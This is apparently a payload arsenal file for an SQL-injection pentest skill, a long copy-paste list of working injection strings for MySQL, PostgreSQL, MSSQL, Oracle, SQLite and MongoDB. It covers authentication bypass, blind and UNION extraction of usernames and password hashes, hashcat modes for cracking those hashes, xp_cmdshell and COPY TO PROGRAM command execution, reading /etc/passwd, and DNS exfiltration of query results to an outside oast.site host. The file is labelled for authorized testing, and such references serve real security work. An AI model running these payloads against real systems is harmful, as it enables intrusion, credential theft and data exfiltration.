# SQLi Payload Arsenal — `godmode-sqli`

Exhaustive, copy-paste payload set. Authorized testing only. Pick by DBMS and injection context; each block notes when/why it works. `SKILL.md` carries the curated subset and the methodology — this file is the long tail.

Legend: `-- -` = safe comment (trailing space); replace `{COL}`/`{TBL}`/`{DB}` as needed.

---

## 1. Detection probes (DBMS-agnostic)

```
'        "        `        \        ;        --      #       /*
'||'     '+'      ' '      ')       '))      ')) -- -
' OR '1'='1       ' OR 1=1-- -      ' OR 1=1#        ' OR 1=1/*
" OR "1"="1       ) OR (1=1-- -     ') OR ('1'='1
1' AND '1'='1     1' AND '1'='2     (numeric vs string differential)
```

## 2. Time-based (confirm blind, per DBMS)

```sql
-- MySQL / MariaDB
' OR SLEEP(5)-- -
' OR IF(1=1,SLEEP(5),0)-- -
' RLIKE SLEEP(5)-- -
' AND (SELECT 1 FROM (SELECT SLEEP(5))x)-- -
' AND BENCHMARK(5000000,MD5(1))-- -                       -- no SLEEP keyword (CPU-bound)
-- PostgreSQL
'; SELECT pg_sleep(5)--
' OR 1=(SELECT 1 FROM pg_sleep(5))--
'||(SELECT CASE WHEN(1=1)THEN pg_sleep(5)ELSE pg_sleep(0)END)--
' AND 1=(SELECT COUNT(*) FROM generate_series(1,20000000))--   -- no pg_sleep keyword (CPU-bound)
-- MSSQL
'; WAITFOR DELAY '0:0:5'--
' IF(1=1) WAITFOR DELAY '0:0:5'--
-- Oracle
' AND 1=DBMS_PIPE.RECEIVE_MESSAGE('a',5)--
' AND 1=(SELECT COUNT(*) FROM all_users t1,all_users t2,all_users t3)--  (heavy query, no sleep priv)
-- SQLite (no sleep)
' AND 1=(WITH RECURSIVE c(x)AS(SELECT 1 UNION ALL SELECT x+1 FROM c LIMIT 5000000)SELECT COUNT(*)FROM c)-- -
```

## 3. Boolean-based blind extraction

```sql
-- generic single-bit oracle (binary search ASCII)
' AND ASCII(SUBSTRING(({SUBQUERY}),{POS},1))>{N}-- -
' AND (SELECT SUBSTRING({COL},{POS},1) FROM {TBL} LIMIT 1)='a'-- -       -- MySQL
' AND SUBSTR((SELECT {COL} FROM {TBL} FETCH FIRST 1 ROWS ONLY),{POS},1)='a'--  -- Oracle
-- length first
' AND LENGTH((SELECT {COL} FROM {TBL} LIMIT 1))={N}-- -
```

## 4. Error-based (leak in messages)

```sql
-- MySQL / MariaDB (extractvalue/updatexml XPATH error, current per PortSwigger cheat sheet; 0x7e = '~')
' AND extractvalue(1,concat(0x7e,(SELECT {COL} FROM {TBL} LIMIT 1)))-- -
' AND updatexml(1,concat(0x7e,(SELECT version())),1)-- -
' AND (SELECT 1 FROM(SELECT COUNT(*),concat((SELECT version()),floor(rand(0)*2))x FROM information_schema.tables GROUP BY x)a)-- -   (double-query, legacy MySQL)
-- PostgreSQL
' AND 1=CAST((SELECT {COL} FROM {TBL} LIMIT 1) AS int)--
-- MSSQL
' AND 1=CONVERT(int,(SELECT TOP 1 {COL} FROM {TBL}))--
' AND 1=(SELECT TOP 1 {COL} FROM {TBL} FOR XML PATH(''))--
-- Oracle
' AND 1=CTXSYS.DRITHSX.SN(1,(SELECT banner FROM v$version WHERE rownum=1))--
```

### Conditional-error oracles (PortSwigger cheat sheet; error only when COND holds)
```sql
' AND (SELECT CASE WHEN (COND) THEN TO_CHAR(1/0) ELSE NULL END FROM dual) IS NULL--        -- Oracle
' AND 1=(SELECT CASE WHEN (COND) THEN 1/0 ELSE 1 END)--                                    -- MSSQL
' AND 1=(SELECT CASE WHEN (COND) THEN 1/(SELECT 0) ELSE 1 END)--                           -- PostgreSQL
' AND (SELECT IF(COND,(SELECT table_name FROM information_schema.tables),'a'))='a'-- -     -- MySQL
```

## 5. UNION-based

```sql
-- column count
' ORDER BY 1-- -   (increment to error)      ' UNION SELECT NULL-- -  (add NULLs)
-- find string column
' UNION SELECT 'x',NULL,NULL-- -
-- MySQL schema walk
' UNION SELECT schema_name,NULL FROM information_schema.schemata-- -
' UNION SELECT table_name,NULL FROM information_schema.tables WHERE table_schema=database()-- -
' UNION SELECT column_name,NULL FROM information_schema.columns WHERE table_name=0x7573657273-- -   (hex 'users')
' UNION SELECT group_concat(username,0x3a,password),NULL FROM users-- -
-- PostgreSQL
' UNION SELECT table_name,NULL FROM information_schema.tables--
' UNION SELECT string_agg(usename||':'||passwd,',') ,NULL FROM pg_shadow--
-- MSSQL
' UNION SELECT name,NULL FROM sysobjects WHERE xtype='U'--
' UNION SELECT name,NULL FROM syscolumns WHERE id=OBJECT_ID('users')--
-- Oracle
' UNION SELECT table_name,NULL FROM all_tables--
' UNION SELECT column_name,NULL FROM all_tab_columns WHERE table_name='USERS'--
```

## 6. Authentication bypass

```sql
' OR 1=1-- -          admin'-- -          admin'#          admin'/*
' OR '1'='1'-- -      ' OR 1=1 LIMIT 1-- -
') OR ('1'='1'-- -    " OR ""="
' UNION SELECT 1,'admin','hash'-- -
```

## 7. Second-order
Store on one request, trigger on another:
```
register username: admin'-- -        then trigger via password-reset/profile/search
register username: a' UNION SELECT ...-- -
sqlmap: --second-url / --second-req
```

## 8. NoSQL (MongoDB) operator injection

```json
{"username":"admin","password":{"$ne":null}}
{"username":{"$gt":""},"password":{"$gt":""}}
{"username":{"$regex":"^adm"},"password":{"$ne":"x"}}
{"$where":"this.password.length>0"}
{"username":{"$in":["admin","root"]}}
```
URL form: `username[$ne]=x&password[$ne]=x`

Syntax injection into string-built filters (SensePost, 2025-03-11): duplicate keys are "last value wins", so an
injected key can override an earlier condition; conditions after the injection point cannot be overridden.
```text
'||1        '||1||'x        '||1%00        ","username":{"$ne":""}        ","username":{"$ne":""},"$where":"1
```
Full NoSQL coverage: `godmode-nosql-injection`.

## 9. ORM / query-builder injection

```text
# nested operator keys reaching the builder (validate/allowlist keys)
?filter[role][$ne]=user          ?orderBy=(CASE WHEN ... )
Prisma:  queryRaw / $queryRawUnsafe fragments
Sequelize: sequelize.literal(), {[Op.and]: raw}
Django:  .extra(where=[...]) , .raw("... %s")  -> raw-fragment sinks
Hibernate/JPA: string-built HQL, @Query with concat
```

ORM Leak (filter field/operator control, no SQL syntax needed) is covered in `godmode-orm-leak`. Representative
shapes from elttam (2024-07-08, 2025-12-18): `filter[createdBy][resetToken][startsWith]=06` (Prisma),
`?q=password=~<prefix>` (Harbor, CVE-2025-30086), `created_by__user__password__startswith=` (Django/Beego relations).
Django kwargs-expansion sinks: CVE-2024-42005, CVE-2025-57833, CVE-2025-64459.

## 10. Stacked queries / escalation (DESTRUCTIVE — gate, authorize, safe-PoC only)

```sql
-- MSSQL OS command (xp_cmdshell)
'; EXEC sp_configure 'show advanced options',1;RECONFIGURE;EXEC sp_configure 'xp_cmdshell',1;RECONFIGURE;EXEC xp_cmdshell 'whoami'--
-- MSSQL linked-server / OLE automation (where enabled)
'; EXEC sp_linkedservers--
-- PostgreSQL command exec (superuser or member of pg_execute_server_program; file COPY needs
-- pg_read_server_files / pg_write_server_files — PostgreSQL COPY docs)
'; COPY (SELECT 1) TO PROGRAM 'id'--
'; CREATE TABLE t(x text); COPY t FROM PROGRAM 'id'--
-- MySQL file (FILE priv, secure_file_priv permitting)
' UNION SELECT LOAD_FILE('/etc/passwd')-- -
' UNION SELECT 'gm-canary' INTO OUTFILE '/var/www/html/gm-<id>.txt'-- -      -- canary proves write; no webshell
```

## 11. DBMS-specific data targets

| DBMS | Version | Current user | Hashes |
|---|---|---|---|
| MySQL | `@@version` | `current_user()` | `SELECT user,authentication_string FROM mysql.user` |
| PostgreSQL | `version()` | `current_user` | `SELECT usename,passwd FROM pg_shadow` |
| MSSQL | `@@version` | `SUSER_SNAME()` | `SELECT name,password_hash FROM sys.sql_logins` |
| Oracle | `banner FROM v$version` | `SELECT user FROM dual` | `SELECT name,spare4 FROM sys.user$` |

Hash formats changed: PostgreSQL defaults to `password_encryption = scram-sha-256`, so `pg_shadow.passwd` is a
`SCRAM-SHA-256$...` verifier (md5 only on legacy roles). MySQL 8.x/9.x defaults to `caching_sha2_password`
(`$A$005*...` in `authentication_string`); `mysql_native_password` was not loaded by default in 8.4 and removed in 9.0.

hashcat modes (checked in hashcat's module sources and docs/changes.txt, 2026-12-31):

| Hash | Mode |
|---|---|
| MySQL4.1/MySQL5 (`mysql_native_password`, legacy) | `-m 300` |
| MySQL `$A$` (sha256crypt, `caching_sha2_password`) | `-m 7401` |
| PostgreSQL md5 (legacy) | `-m 12` |
| PostgreSQL SCRAM-SHA-256 | `-m 28600` (listed as 40055 since hashcat 8.0; the old number still works) |
| MSSQL 2005/2008 | `-m 132` |
| MSSQL 2012-2022 | `-m 1731` |
| Oracle S: (11g+) | `-m 112` |
| Oracle T: (12c+) | `-m 12300` (listed as 40036 since hashcat 8.0) |

## 12. OAST data exfiltration (PortSwigger cheat sheet)

```sql
-- MSSQL
declare @p varchar(1024);set @p=(SELECT YOUR-QUERY);exec('master..xp_dirtree "//'+@p+'.<id>.oast.site/a"')
-- PostgreSQL (superuser or pg_execute_server_program)
create OR replace function f() returns void as $$ declare c text; declare p text; begin SELECT into p (SELECT YOUR-QUERY); c := 'copy (SELECT '''') to program ''nslookup '||p||'.<id>.oast.site'''; execute c; END; $$ language plpgsql security definer; SELECT f();
-- Oracle (unpatched, no special privilege; XXE inside xmltype)
SELECT EXTRACTVALUE(xmltype('<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE root [ <!ENTITY % remote SYSTEM "http://'||(SELECT YOUR-QUERY)||'.<id>.oast.site/"> %remote;]>'),'/l') FROM dual
-- MySQL (Windows only, UNC path)
SELECT YOUR-QUERY INTO OUTFILE '\\\\<id>.oast.site\a'
```
Keep exfiltrated values to non-sensitive facts (`version()`, `current_user`); DNS labels max 63 chars.

## 13. Prepared-statement edge cases (detection only)

PHP PDO emulated prepares (Kues, Searchlight Cyber, 2025-07-21). Preconditions: emulation on (pdo_mysql default),
a hand-escaped fragment and a bound parameter in the same query, PHP <= 8.3 (8.4 has per-driver scanners).

```text
col=%00        -> SQL syntax error                              (fragment reaches the query)
col=?%00       -> "number of bound variables does not match"    (PDO bound your ?)
col=?%23%00    -> error changes                                 (value reached the query)
```
Shape on pdo_pgsql / PHP <= 8.3 (backslash-escape assumption): `SELECT * FROM fruit WHERE sku = '\''?' AND name = ?`.
The weaponised payload is in the source; report as "emulated prepares + mixed fragment", fix = disable emulation.
